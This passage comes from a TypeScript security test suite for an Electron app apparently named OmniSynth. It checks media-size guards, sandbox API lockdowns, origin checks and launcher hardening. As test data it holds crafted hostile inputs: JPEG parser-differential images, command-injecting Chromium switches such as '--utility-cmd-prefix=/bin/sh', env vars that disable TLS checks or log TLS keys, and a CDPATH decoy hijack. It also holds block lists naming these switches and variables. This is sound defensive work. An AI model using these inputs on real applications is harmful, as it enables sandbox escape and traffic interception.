      makeOggPage(0x02, 0, 0, 0, [opusHead.length], opusHead),
      makeOggPage(0x00, 0, 0, 1, [opusTags.length], opusTags),
    ];
    let seq = 2;
    for (let i = 0; i < 40; i++) {
      pages.push(makeOggPage(0x00, 0xffffffff, 0xffffffff, seq++, [255], pktHead));
      pages.push(makeOggPage(0x00, 0, 0, seq++, [0], new Uint8Array(0)));
    }
    const oggBuf = concat(...pages);
    const est = estimateEncodedAudioSamples(oggBuf, 10_000, 48000);
    assert.equal(est.ok, false, "Ogg Opus continued packet without 0x01 continuation bit on tail page must bill 5760 samples/ch");
    const estLarge = estimateEncodedAudioSamples(oggBuf, 10_000_000, 48000);
    assert.equal(estLarge.ok, true);
    if (estLarge.ok) {
      assert.ok(estLarge.samples >= 40 * 5760 * 2, `Expected >= ${40 * 5760 * 2} stereo samples, got ${estLarge.samples}`);
    }
  }

  // 3. decodeDataUrlBytes UTF-8 encodes non-ASCII chars in non-base64 data: URLs (closing JPEG COM parser differential).
  {
    const pct = (bytes: Uint8Array) => Array.from(bytes, (b) => `%${b.toString(16).padStart(2, "0")}`).join("");
    const real65535Sof = new Uint8Array([0xff, 0xc0, 0x00, 0x0b, 0x08, 0xff, 0xff, 0xff, 0xff, 0x01, 0x01, 0x11, 0x00]);
    const decoy1x1Sof = new Uint8Array([0xff, 0xc0, 0x00, 0x0b, 0x08, 0x00, 0x01, 0x00, 0x01, 0x01, 0x01, 0x11, 0x00]);
    const eoi = new Uint8Array([0xff, 0xd9]);
    const N = real65535Sof.length; // 13
    const soiAndComHdr = new Uint8Array([0xff, 0xd8, 0xff, 0xfe, ((2 + 2 * N) >> 8) & 0xff, (2 + 2 * N) & 0xff]);
    const url = `data:image/jpeg,${pct(soiAndComHdr)}${"\u00a0".repeat(N)}${pct(real65535Sof)}${pct(decoy1x1Sof)}${pct(eoi)}`;
    const dec = decodeDataUrlBytes(url, 4096);
    assert.equal(dec.ok, true);
    if (dec.ok) {
      const dim = inspectEncodedImageDimensions(dec.bytes);
      assert.deepEqual(dim, { ok: true, width: 65535, height: 65535, format: "jpeg", aspectUncertain: true });
    }
    assert.throws(
      () => assertSafeCssDataImages(`background-image: url("${url}");`),
      /65535x65535|exceeds maximum/,
      "CSS data: URL with non-ASCII UTF-8 bytes in JPEG COM must see 65535x65535 and throw",
    );
  }

  // 4. Child-process runtime tests for Blob/File endings:"native", AudioWorkletNode processorOptions clone guard,
  //    AudioContext.createMediaStreamDestination disable + MediaStream/MediaStreamTrack epoch wrapping, and navigator.mediaSession block.
  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared", "graphics-budget.ts")).href;
  const audioUrl = pathToFileURL(resolve(process.cwd(), "shared", "audio-budget.ts")).href;
  const frameUrl = pathToFileURL(resolve(process.cwd(), "shared", "frame-sandbox.ts")).href;
  const childScript = `
    import assert from "node:assert/strict";

    class FakeImageData {
      constructor(w, h) {
        this._w = w; this._h = h; this._data = new Uint8ClampedArray(w * h * 4);
      }
      get width() { if (!(this instanceof FakeImageData)) throw new TypeError("Illegal invocation"); return this._w; }
      get height() { if (!(this instanceof FakeImageData)) throw new TypeError("Illegal invocation"); return this._h; }
      get data() { if (!(this instanceof FakeImageData)) throw new TypeError("Illegal invocation"); return this._data; }
    }
    globalThis.ImageData = FakeImageData;
    const origStructuredClone = globalThis.structuredClone;
    globalThis.structuredClone = function(val, opts) {
      if (val && typeof val === "object" && val.img instanceof FakeImageData) {
        return { img: new FakeImageData(val.img.width, val.img.height) };
      }
      return origStructuredClone(val, opts);
    };

    class FakeMediaStreamTrack extends EventTarget {
      constructor() { super(); this._onended = null; }
      get onended() { return this._onended; }
      set onended(fn) { this._onended = fn; }
    }
    class FakeMediaStream extends EventTarget {
      constructor() { super(); this._onaddtrack = null; this._track = new FakeMediaStreamTrack(); }
      get onaddtrack() { return this._onaddtrack; }
      set onaddtrack(fn) { this._onaddtrack = fn; }
      getTracks() { return [this._track]; }
    }
    class FakeAudioContext extends EventTarget {
      createMediaStreamDestination() { return { stream: new FakeMediaStream() }; }
      createMediaStreamSource() { return {}; }
      createMediaStreamTrackSource() { return {}; }
    }
    class FakeAudioWorkletNode extends EventTarget {
      constructor(ctx, name, opts) {
        super();
        this.ctx = ctx; this.name = name; this.opts = opts;
      }
    }
    class FakeNavigator {}
    Object.defineProperty(FakeNavigator.prototype, "mediaSession", {
      configurable: true,
      enumerable: true,
      get() { return { setActionHandler() {} }; },
    });
    globalThis.Navigator = FakeNavigator;
    Object.defineProperty(globalThis, "navigator", { value: new FakeNavigator(), configurable: true });
    globalThis.MediaStream = FakeMediaStream;
    globalThis.MediaStreamTrack = FakeMediaStreamTrack;
    globalThis.MediaStreamAudioDestinationNode = class {};
    globalThis.MediaSession = class {};
    globalThis.MediaMetadata = class {};
    globalThis.AudioContext = FakeAudioContext;
    globalThis.BaseAudioContext = FakeAudioContext;
    globalThis.AudioWorkletNode = FakeAudioWorkletNode;

    const trackedBlobUrls = new Map();
    let urlCounter = 0;
    globalThis.URL.createObjectURL = (b) => {
      const u = "blob:null/" + (++urlCounter);
      trackedBlobUrls.set(u, b);
      return u;
    };

    const { installUntrustedFrameSandbox, installScopedEventListeners } = await import(${JSON.stringify(frameUrl)});
    const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
    const { installAudioAllocationGuards } = await import(${JSON.stringify(audioUrl)});
    // Let Node 22's lazy undici llhttp WebAssembly initialization settle before
    // installUntrustedFrameSandbox() deletes globalThis.WebAssembly.
    if (typeof fetch === "function") {
      try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
    }
    await new Promise((r) => setTimeout(r, 50));

    installUntrustedFrameSandbox({ label: "Pass49Frame" });
    installGraphicsAllocationGuards();
    installAudioAllocationGuards();
    const scoped = installScopedEventListeners({ label: "Pass49Frame" });

    // 4a. Blob/File with endings: "native" cannot use CRLF->LF differential to mark a 65535x65535 JPEG as blobRasterSafe.
    const decoySofAndSos = new Uint8Array([
      0xff, 0xc0, 0x00, 0x0b, 0x08, 0x00, 0x01, 0x00, 0x01, 0x01, 0x01, 0x11, 0x00,
      0xff, 0xda, 0x00, 0x08, 0x01, 0x01, 0x00, 0x00, 0x3f, 0x00,
    ]); // 23 bytes
    const real65535Sof = new Uint8Array([
      0xff, 0xc0, 0x00, 0x0b, 0x08, 0xff, 0xff, 0xff, 0xff, 0x01, 0x01, 0x11, 0x00,
      0xff, 0xd9,
    ]);
    const N = decoySofAndSos.length; // 23
    const soiAndCom = new Uint8Array([0xff, 0xd8, 0xff, 0xfe, 0x00, 2 + 2 * N]);
    const evilBlob = new Blob([soiAndCom, "\\r\\n".repeat(N), decoySofAndSos, real65535Sof], { type: "image/jpeg", endings: "native" });
    assert.throws(() => URL.createObjectURL(evilBlob), /rejected oversized or invalid raster image Blob/, "Blob with endings:'native' must reject 65535x65535 JPEG");
    const evilFile = new File([soiAndCom, "\\r\\n".repeat(N), decoySofAndSos, real65535Sof], "a.jpg", { type: "image/jpeg", endings: "native" });
    assert.throws(() => URL.createObjectURL(evilFile), /rejected oversized or invalid raster image Blob/, "File with endings:'native' must reject 65535x65535 JPEG");

    // 4b. AudioWorkletNode processorOptions rejects ImageData structured-clone smuggling.
    const ctx = new AudioContext();
    const imgData = new ImageData(4, 4);
    assert.throws(
      () => new AudioWorkletNode(ctx, "safe-proc", { processorOptions: { img: imgData } }),
      /graphics surfaces outside the graphics memory budget/,
      "AudioWorkletNode processorOptions must reject ImageData",
    );
    const okNode = new AudioWorkletNode(ctx, "safe-proc", { processorOptions: { gain: 0.5 } });
    assert.equal(okNode.opts.processorOptions.gain, 0.5);

    // 4c. AudioContext MediaStream factories & navigator.mediaSession are disabled, and MediaStreamTrack.onended is epoch-scoped.
    assert.throws(() => ctx.createMediaStreamDestination(), /disabled in Pass49Frame/);
    assert.throws(() => ctx.createMediaStreamSource(), /disabled in Pass49Frame/);
    assert.throws(() => ctx.createMediaStreamTrackSource(), /disabled in Pass49Frame/);
    assert.equal(globalThis.MediaStreamAudioDestinationNode, undefined);
    assert.equal(globalThis.MediaSession, undefined);
    assert.equal(globalThis.MediaMetadata, undefined);
    assert.equal(navigator.mediaSession, undefined);
    const leakedTrack = new FakeMediaStreamTrack();
    let endedHits = 0;
    leakedTrack.onended = () => { endedHits++; };
    leakedTrack.onended({});
    assert.equal(endedHits, 1);
    scoped.resetEpoch();
    leakedTrack.onended({});
    assert.equal(endedHits, 1, "MediaStreamTrack.onended from prior epoch must not fire after resetEpoch()");
    console.log("PASS49_SANDBOX_OK");
  `;
  const child = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(child.status, 0, `Pass 49 sandbox child test failed:\n${child.stderr}`);
  assert.match(child.stdout, /PASS49_SANDBOX_OK/);

  // 5. Dangerous packaged Chromium switches detection & stripping.
  assert.deepEqual(
    findFatalPackagedChromiumSwitches(["/app/OmniSynth", "--utility-cmd-prefix=/bin/sh", "--disable-web-security", "--", "--no-sandbox"]),
    ["utility-cmd-prefix", "disable-web-security"],
  );
  assert.deepEqual(
    findFatalPackagedChromiumSwitches(["/app/OmniSynth", "--gpu-launcher=id", "-NO-SANDBOX"]),
    ["gpu-launcher", "no-sandbox"],
  );
  assert.deepEqual(
    findFatalPackagedChromiumSwitches(["/app/OmniSynth", "--omnisynth-cli", "--version"], { hasSwitch: (sw) => sw === "browser-subprocess-path" }),
    ["browser-subprocess-path"],
  );
  for (const sw of ["gpu-launcher", "utility-cmd-prefix", "renderer-cmd-prefix", "browser-subprocess-path", "no-sandbox", "disable-web-security"]) {
    assert.ok(FATAL_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in FATAL_PACKAGED_CHROMIUM_SWITCHES`);
    assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in DANGEROUS_PACKAGED_CHROMIUM_SWITCHES`);
  }
  for (const sw of ["proxy-server", "ignore-certificate-errors", "host-resolver-rules", "remote-debugging-port", "user-data-dir"]) {
    assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in DANGEROUS_PACKAGED_CHROMIUM_SWITCHES`);
  }

  // 6. assertMatchingDittoOrigins blocks cross-origin non-default Ditto API / Router pairs while preserving valid pairs.
  assert.doesNotThrow(() => assertMatchingDittoOrigins("https://api.heyditto.ai", "https://router.heyditto.ai"));
  assert.doesNotThrow(() => assertMatchingDittoOrigins("https://staging-api.heyditto.ai", "https://staging-router.heyditto.ai"));
  assert.doesNotThrow(() => assertMatchingDittoOrigins("https://ditto.corp.example", "https://ditto.corp.example"));
  assert.doesNotThrow(() => assertMatchingDittoOrigins("http://127.0.0.1:4100", "http://127.0.0.1:4101"));
  assert.throws(() => assertMatchingDittoOrigins("https://staging-api.heyditto.ai", "https://attacker.example"), /non-heyditto\.ai/);
  assert.throws(() => assertMatchingDittoOrigins("https://staging-api.heyditto.ai", "http://127.0.0.1:4101"), /non-HTTPS/);
  assert.throws(() => assertMatchingDittoOrigins("https://staging-api.heyditto.ai", "https://router.heyditto.ai"), /without a matching DITTO_ROUTER_BASE/);
  assert.throws(() => assertMatchingDittoOrigins("https://ditto.corp.example", "https://attacker.example"), /mismatched DITTO_ROUTER_BASE origin/);
  assert.throws(() => assertMatchingDittoOrigins("http://127.0.0.1:4100", "https://attacker.example"), /non-loopback/);
  assert.throws(() => assertMatchingDittoOrigins("https://api.heyditto.ai", "https://staging-router.heyditto.ai"), /non-default DITTO_ROUTER_BASE/);

  // 7. build/bin/omnisynth unsets CDPATH and uses `--` terminators; verify decoy CDPATH cannot hijack relative invocation.
  const launcherSrc = readFileSync(resolve(process.cwd(), "build", "bin", "omnisynth"), "utf8");
  assert.match(launcherSrc, /^unset CDPATH$/m);
  assert.match(launcherSrc, /readlink -- "\$self"/);
  assert.match(launcherSrc, /dirname -- "\$self"/);
  assert.match(launcherSrc, /CDPATH='' cd -- "\$\(dirname -- "\$self"\)\/\.\."/);
  const tmpDir = mkdtempSync(join(tmpdir(), "omnisynth-cdpath-"));
  try {
    const decoyRes = join(tmpDir, "decoy", "Contents", "Resources");
    const decoyMac = join(tmpDir, "decoy", "Contents", "MacOS");
    mkdirSync(join(decoyRes, "bin"), { recursive: true });
    mkdirSync(decoyMac, { recursive: true });
    const decoyBin = join(decoyMac, "OmniSynth");
    writeFileSync(decoyBin, "#!/bin/sh\necho DECOY_HIJACKED\n");
    chmodSync(decoyBin, 0o755);

    const realRes = join(tmpDir, "real", "Contents", "Resources");
    const realMac = join(tmpDir, "real", "Contents", "MacOS");
    mkdirSync(join(realRes, "bin"), { recursive: true });
    mkdirSync(realMac, { recursive: true });
    const realBin = join(realMac, "OmniSynth");
    writeFileSync(realBin, "#!/bin/sh\necho REAL_OK\n");
    chmodSync(realBin, 0o755);
    const realLauncher = join(realRes, "bin", "omnisynth");
    writeFileSync(realLauncher, launcherSrc);
    chmodSync(realLauncher, 0o755);

    const res = spawnSync("/bin/sh", ["Contents/Resources/bin/omnisynth", "--version"], {
      cwd: join(tmpDir, "real"),
      env: { PATH: "/usr/bin:/bin", CDPATH: join(tmpDir, "decoy") },
      encoding: "utf8",
      timeout: 5000,
    });
    assert.equal(res.status, 0, `Launcher failed under CDPATH: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "REAL_OK", "CDPATH must not divert bundled CLI launcher to decoy binary");
  } finally {
    rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("Pass 50: MP4 wfex/out-of-stsd codec boxes & srat resampling, SecureContext sandbox APIs, packaged CLI LaunchServices/TLS-env/Chromium switches, and canonical defaultUserData", async () => {
  const {
    DANGEROUS_PACKAGED_CHROMIUM_SWITCHES,
    FATAL_PACKAGED_CHROMIUM_SWITCHES,
    findFatalPackagedChromiumSwitches,
    findFatalPackagedEnvVars,
    isBlockedPackagedCliLaunch,
    resolveTrustedDefaultUserDataDir,
    SCRUBBED_PACKAGED_ENV_VARS,
  } = await import("../../electron/ipc-guard.ts");

  const u32 = (n: number) => Buffer.from([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const box = (type: string, ...parts: Buffer[]) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([u32(8 + body.length), Buffer.from(type, "ascii"), body]);
  };
  const fullBox = (type: string, verFlags: number, ...parts: Buffer[]) => box(type, u32(verFlags), ...parts);
  const ftyp = box("ftyp", Buffer.from("isom\x00\x00\x02\x00isommp41", "latin1"));
  const mvhd = fullBox("mvhd", 0, Buffer.alloc(8), u32(1000), u32(1000), Buffer.alloc(80));
  const mdhd = fullBox("mdhd", 0, Buffer.alloc(8), u32(48000), u32(48000), Buffer.alloc(4));
  const hdlr = (h: string) => fullBox("hdlr", 0, Buffer.alloc(4), Buffer.from(h, "ascii"), Buffer.alloc(13));
  const stts = fullBox("stts", 0, u32(1), u32(100), u32(1024));
  const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(100), u32(1));
  const stsz = fullBox("stsz", 0, u32(72), u32(100));
  const stco = fullBox("stco", 0, u32(1), u32(4096));
  const visualHeader = () => {
    const buf = Buffer.alloc(78);
    buf.writeUInt16BE(1, 6);
    buf.writeUInt16BE(640, 24);
    buf.writeUInt16BE(480, 26);
    return buf;
  };
  const sowtHeader = (ch = 2, sr = 48000) =>
    Buffer.from([
      0, 0, 0, 0, 0, 0, 0, 1,
      0, 0, 0, 0, 0, 0, 0, 0,
      (ch >>> 8) & 0xff, ch & 0xff, 0, 16, 0, 0, 0, 0,
      (sr >>> 8) & 0xff, sr & 0xff, 0, 0,
    ]);
  // WAVEFORMATEX payload (tag=0x0055 MP3, ch=2, sr=8000)
  const wfexBox = box(
    "wfex",
    Buffer.from([
      0x55, 0x00, 0x02, 0x00, 0x40, 0x1f, 0x00, 0x00,
      0x00, 0x04, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
      0x00, 0x00,
    ]),
  );
  const audioEsdsMp3 = fullBox(
    "esds",
    0,
    Buffer.from([0x03, 0x10, 0x00, 0x01, 0x00, 0x04, 0x08, 0x6b, 0x15, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x06, 0x01, 0x02]),
  );
  const benignSounStsd = fullBox("stsd", 0, u32(1), box("sowt", sowtHeader(1, 48000)));
  const benignSounTrak = box(
    "trak",
    box(
      "mdia",
      mdhd,
      hdlr("soun"),
      box("minf", box("stbl", benignSounStsd, fullBox("stts", 0, u32(1), u32(16), u32(1)), fullBox("stsc", 0, u32(1), u32(1), u32(16), u32(1)), fullBox("stsz", 0, u32(2), u32(16)), stco)),
    ),
  );

  // 1a. MP4 wfex inside VisualSampleEntry (+86), AudioSampleEntry, and stbl must all fail closed.
  const videWfexMp4 = Buffer.concat([
    ftyp,
    box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr("vide"), box("minf", box("stbl", fullBox("stsd", 0, u32(1), box("avc1", visualHeader(), wfexBox)), stts, stsc, stsz, stco)))), benignSounTrak),
  ]);
  assert.equal(estimateEncodedAudioSamples(videWfexMp4, 32_000_000, 48000).ok, false, "vide + avc1 + wfex must be rejected");

  const sounWfexStsdMp4 = Buffer.concat([
    ftyp,
    box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr("soun"), box("minf", box("stbl", fullBox("stsd", 0, u32(1), box("sowt", sowtHeader(2, 48000), wfexBox)), stts, stsc, stsz, stco))))),
  ]);
  assert.equal(estimateEncodedAudioSamples(sounWfexStsdMp4, 32_000_000, 48000).ok, false, "soun + sowt + wfex in stsd must be rejected");

  const sounWfexStblMp4 = Buffer.concat([
    ftyp,
    box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr("soun"), box("minf", box("stbl", benignSounStsd, wfexBox, stts, stsc, stsz, stco))))),
  ]);
  assert.equal(estimateEncodedAudioSamples(sounWfexStblMp4, 32_000_000, 48000).ok, false, "wfex in stbl must be rejected");

  // 1b. Codec descriptor / config boxes (esds, dOps, dfLa, alac, dac3, dec3, glbl, pcmC, srat) outside stsd must fail closed.
  for (const [label, extraBox] of [
    ["esds", audioEsdsMp3],
    ["dOps", box("dOps", Buffer.alloc(11))],
    ["dfLa", fullBox("dfLa", 0, Buffer.alloc(38))],
    ["alac", fullBox("alac", 0, Buffer.alloc(24))],
    ["dac3", box("dac3", Buffer.alloc(3))],
    ["dec3", box("dec3", Buffer.alloc(4))],
    ["glbl", box("glbl", Buffer.alloc(8))],
    ["pcmC", fullBox("pcmC", 0, Buffer.from([0x01, 0x10]))],
    ["srat", fullBox("srat", 0, u32(3000))],
  ] as const) {
    const outOfStsdMp4 = Buffer.concat([
      ftyp,
      box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr("soun"), box("minf", box("stbl", benignSounStsd, extraBox, stts, stsc, stsz, stco))))),
    ]);
    assert.equal(estimateEncodedAudioSamples(outOfStsdMp4, 32_000_000, 48000).ok, false, `${label} placed in stbl outside stsd must be rejected`);
  }

  // 1c. srat inside AudioSampleEntry applies resampling amplification and rejects invalid/out-of-range rates; srat in VisualSampleEntry fails closed.
  const makeSowtWithSrat = (sratHz: number, chunkCount: number, samplesPerChunk: number) => {
    const offsets: Buffer[] = [];
    for (let i = 0; i < chunkCount; i++) offsets.push(u32(4096));
    const stcoMany = fullBox("stco", 0, u32(chunkCount), ...offsets);
    const stscMany = fullBox("stsc", 0, u32(1), u32(1), u32(samplesPerChunk), u32(1));
    const totalFrames = chunkCount * samplesPerChunk;
    const sttsMany = fullBox("stts", 0, u32(1), u32(totalFrames), u32(1));
    const stszMany = fullBox("stsz", 0, u32(4), u32(totalFrames));
    return Buffer.concat([
      ftyp,
      box(
        "moov",
        mvhd,
        box(
          "trak",
          box(
            "mdia",
            mdhd,
            hdlr("soun"),
            box("minf", box("stbl", fullBox("stsd", 0, u32(1), box("sowt", sowtHeader(2, 48000), fullBox("srat", 0, u32(sratHz)))), sttsMany, stscMany, stszMany, stcoMany)),
          ),
        ),
      ),
    ]);
  };
  const sratSmall = estimateEncodedAudioSamples(makeSowtWithSrat(3000, 1, 1000), 32_000_000, 48000);
  assert.equal(sratSmall.ok, true);
  if (sratSmall.ok) {
    assert.ok(sratSmall.samples >= 32_000, `srat=3000 on 1000 stereo frames must account for 16x resampling (got ${sratSmall.samples})`);
  }
  const sratBlowup = estimateEncodedAudioSamples(makeSowtWithSrat(3000, 1500, 1000), 32_000_000, 48000);
  assert.equal(sratBlowup.ok, false, "srat=3000 amplifying 1.5M stereo frames to 48M resampled samples must exceed 32M budget");
  assert.equal(estimateEncodedAudioSamples(makeSowtWithSrat(100, 1, 100), 32_000_000, 48000).ok, false, "srat < 1000 Hz must be rejected");
  assert.equal(estimateEncodedAudioSamples(makeSowtWithSrat(500_000, 1, 100), 32_000_000, 48000).ok, false, "srat > 384000 Hz must be rejected");
  const videSratMp4 = Buffer.concat([
    ftyp,
    box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr("vide"), box("minf", box("stbl", fullBox("stsd", 0, u32(1), box("avc1", visualHeader(), fullBox("srat", 0, u32(3000)))), stts, stsc, stsz, stco)))), benignSounTrak),
  ]);
  assert.equal(estimateEncodedAudioSamples(videSratMp4, 32_000_000, 48000).ok, false, "vide + srat must be rejected");

  // 2. SecureContext sandbox APIs blocked across shared/frame-sandbox.ts and cli/browser.ts initScript().
  for (const key of [
    "documentPictureInPicture",
    "DocumentPictureInPicture",
    "queryLocalFonts",
    "getScreenDetails",
    "PressureObserver",
    "FileSystemObserver",
  ]) {
    assert.ok(DEFAULT_BLOCKED_GLOBALS.includes(key), `Expected ${key} in DEFAULT_BLOCKED_GLOBALS`);
  }
  const cliInit = initScript(1);
  assert.match(cliInit, /HTMLMediaElement\.prototype,\s*"setSinkId"/);
  assert.match(cliInit, /AudioContext\.prototype,\s*"setSinkId"/);
  const childScript = `
    import assert from "node:assert/strict";
    import { installUntrustedFrameSandbox } from ${JSON.stringify(pathToFileURL(resolve(process.cwd(), "shared", "frame-sandbox.ts")).href)};
    globalThis.documentPictureInPicture = { requestWindow() { return {}; } };
    globalThis.DocumentPictureInPicture = class {};
    globalThis.queryLocalFonts = async () => [];
    globalThis.getScreenDetails = async () => ({});
    globalThis.PressureObserver = class {};
    globalThis.FileSystemObserver = class {};
    class FakeMedia { captureStream() {} setSinkId() {} get remote() { return {}; } }
    class FakeAudioCtx { createMediaStreamDestination() {} createMediaStreamSource() {} createMediaStreamTrackSource() {} setSinkId() {} }
    globalThis.HTMLMediaElement = FakeMedia;
    globalThis.AudioContext = FakeAudioCtx;
    // Let Node 22's lazy undici llhttp WebAssembly initialization settle before
    // installUntrustedFrameSandbox() deletes globalThis.WebAssembly.
    if (typeof fetch === "function") {
      try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
    }
    await new Promise((r) => setTimeout(r, 50));
    installUntrustedFrameSandbox({ label: "Pass50Frame" });
    for (const k of ["documentPictureInPicture", "DocumentPictureInPicture", "queryLocalFonts", "getScreenDetails", "PressureObserver", "FileSystemObserver"]) {
      assert.equal(globalThis[k], undefined, k + " must be disabled");
    }
    assert.throws(() => new FakeMedia().setSinkId("dev"), /disabled in Pass50Frame/);
    assert.throws(() => new FakeAudioCtx().setSinkId("dev"), /disabled in Pass50Frame/);
    console.log("PASS50_SANDBOX_OK");
  `;
  const child = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(child.status, 0, `Pass 50 sandbox child test failed:\n${child.stderr}`);
  assert.match(child.stdout, /PASS50_SANDBOX_OK/);

  // 3. Bundled CLI LaunchServices TCC guard.
  assert.equal(isBlockedPackagedCliLaunch({ isPackaged: true, cliMode: true, platform: "darwin", ppid: 1 }), true);
  assert.equal(isBlockedPackagedCliLaunch({ isPackaged: true, cliMode: true, platform: "darwin", ppid: 4242 }), false);
  assert.equal(isBlockedPackagedCliLaunch({ isPackaged: false, cliMode: true, platform: "darwin", ppid: 1 }), false);
  assert.equal(isBlockedPackagedCliLaunch({ isPackaged: true, cliMode: false, platform: "darwin", ppid: 1 }), false);
  assert.equal(isBlockedPackagedCliLaunch({ isPackaged: true, cliMode: true, platform: "linux", ppid: 1 }), false);

  // 4. Packaged TLS / proxy / keylog env var detection & bundled CLI launcher scrubbing.
  assert.deepEqual(findFatalPackagedEnvVars({}), []);
  assert.deepEqual(findFatalPackagedEnvVars({ NODE_TLS_REJECT_UNAUTHORIZED: "1", NODE_USE_ENV_PROXY: "0" }), []);
  assert.deepEqual(
    findFatalPackagedEnvVars({
      NODE_TLS_REJECT_UNAUTHORIZED: "0",
      NODE_EXTRA_CA_CERTS: "/tmp/rogue.pem",
      NODE_USE_ENV_PROXY: "1",
      SSLKEYLOGFILE: "/tmp/keys.log",
    }),
    ["NODE_TLS_REJECT_UNAUTHORIZED", "NODE_EXTRA_CA_CERTS", "NODE_USE_ENV_PROXY", "SSLKEYLOGFILE"],
  );
  for (const k of ["CHROME_LOG_FILE", "ELECTRON_ENABLE_LOGGING", "ELECTRON_LOG_FILE", "ELECTRON_NO_ASAR"]) {
    assert.ok(SCRUBBED_PACKAGED_ENV_VARS.includes(k), `Expected ${k} in SCRUBBED_PACKAGED_ENV_VARS`);
  }
  const launcherSrc = readFileSync(resolve(process.cwd(), "build", "bin", "omnisynth"), "utf8");
  for (const k of [
    "NODE_TLS_REJECT_UNAUTHORIZED",
    "NODE_EXTRA_CA_CERTS",
    "NODE_USE_ENV_PROXY",
    "SSLKEYLOGFILE",
    "CHROME_LOG_FILE",
    "ELECTRON_ENABLE_LOGGING",
    "ELECTRON_LOG_FILE",
    "ELECTRON_NO_ASAR",
  ]) {
    assert.ok(launcherSrc.includes(k), `build/bin/omnisynth must unset ${k}`);
  }

  // 5. Expanded fatal packaged Chromium switches (and allow-file-access-from-files remains permitted).
  for (const sw of [
    "single-process",
    "in-process-gpu",
    "no-zygote",
    "zygote-cmd-prefix",
    "ssl-key-log-file",
    "trace-startup",
    "trace-startup-file",
    "trace-to-file",
    "trace-config-file",
    "crash-dumps-dir",
    "remote-debugging-pipe",
    "remote-debugging-address",
    "auto-open-devtools-for-tabs",
  ]) {
    assert.ok(FATAL_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in FATAL_PACKAGED_CHROMIUM_SWITCHES`);
    assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in DANGEROUS_PACKAGED_CHROMIUM_SWITCHES`);
  }
  assert.equal(FATAL_PACKAGED_CHROMIUM_SWITCHES.includes("allow-file-access-from-files"), false);
  assert.deepEqual(
    findFatalPackagedChromiumSwitches(["/app/OmniSynth", "--single-process", "--ssl-key-log-file=/tmp/k.log", "--remote-debugging-pipe"]),
    ["single-process", "ssl-key-log-file", "remote-debugging-pipe"],
  );

  // 6. Canonical defaultUserData resists XDG_CONFIG_HOME / HOME spoofing and protects both default profiles.
  const linuxTrusted = resolveTrustedDefaultUserDataDir({
    platform: "linux",
    trustedHome: "/home/alice",
    appDataPath: "/tmp/spoofed-xdg",
  });
  assert.equal(linuxTrusted, "/home/alice/.config/OmniSynth");
  const macTrusted = resolveTrustedDefaultUserDataDir({
    platform: "darwin",
    trustedHome: "/Users/alice",
    appDataPath: "/tmp/spoofed-appdata",
  });
  assert.equal(macTrusted, "/Users/alice/Library/Application Support/OmniSynth");
  assert.equal(
    isDisposableQaProfileDir("/home/alice/.config/OmniSynth", [linuxTrusted, "/tmp/spoofed-xdg/OmniSynth"], {
      resolveReal: (p) => p,
      hasSecretsFile: () => false,
    }),
    false,
    "spoofed XDG_CONFIG_HOME must not allow OMNISYNTH_QA_USER_DATA_DIR to target the real ~/.config/OmniSynth profile",
  );
  assert.equal(
    isDisposableQaProfileDir("/tmp/spoofed-xdg/OmniSynth", [linuxTrusted, "/tmp/spoofed-xdg/OmniSynth"], {
      resolveReal: (p) => p,
      hasSecretsFile: () => false,
    }),
    false,
    "appData default profile must remain protected alongside trusted-home default profile",
  );
  assert.equal(
    isDisposableQaProfileDir("/tmp/qa-isolated-profile", [linuxTrusted, "/tmp/spoofed-xdg/OmniSynth"], {
      resolveReal: (p) => p,
      hasSecretsFile: () => false,
    }),
    true,
  );

  // 7. formatGenerateConsent explicitly surfaces hidden character count on truncated prompts.
  const longConsent = formatGenerateConsent({ prompt: "Make a chill beat " + "x".repeat(400) }, "deep link", false);
  assert.match(longConsent, /… \(418 chars total\) \[118 chars not shown\]/);

  // 8. electron/main.ts wires all Pass 50 startup guards.
  const mainSrc = readFileSync(resolve(process.cwd(), "electron", "main.ts"), "utf8");
  assert.match(mainSrc, /isBlockedPackagedCliLaunch\(\{ isPackaged: app\.isPackaged, cliMode \}\)/);
  assert.match(mainSrc, /findFatalPackagedEnvVars\(process\.env\)/);
  assert.match(mainSrc, /for \(const key of SCRUBBED_PACKAGED_ENV_VARS\)/);
  assert.match(mainSrc, /resolveTrustedDefaultUserDataDir\(\{ appDataPath: app\.getPath\("appData"\) \}\)/);
});

test("Pass 51: MP4 multi-frame/ADTS-in-mp4a & ADTS subframe amplification, SVG transform/filter geometry, HTMLMediaElement lockdown, macOS APFS firmlinks, and Chromium switch/logging guards", async () => {
  const {
    DANGEROUS_PACKAGED_CHROMIUM_SWITCHES,
    FATAL_PACKAGED_CHROMIUM_SWITCHES,
    findFatalPackagedChromiumSwitches,
    findFatalPackagedEnvVars,
    isDisposableQaProfileDir,
    resolveAllowedBridgeAttachmentPath,
  } = await import("../../electron/ipc-guard.ts");
  const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
  const { DEFAULT_BLOCKED_GLOBALS } = await import("../../shared/frame-sandbox.ts");
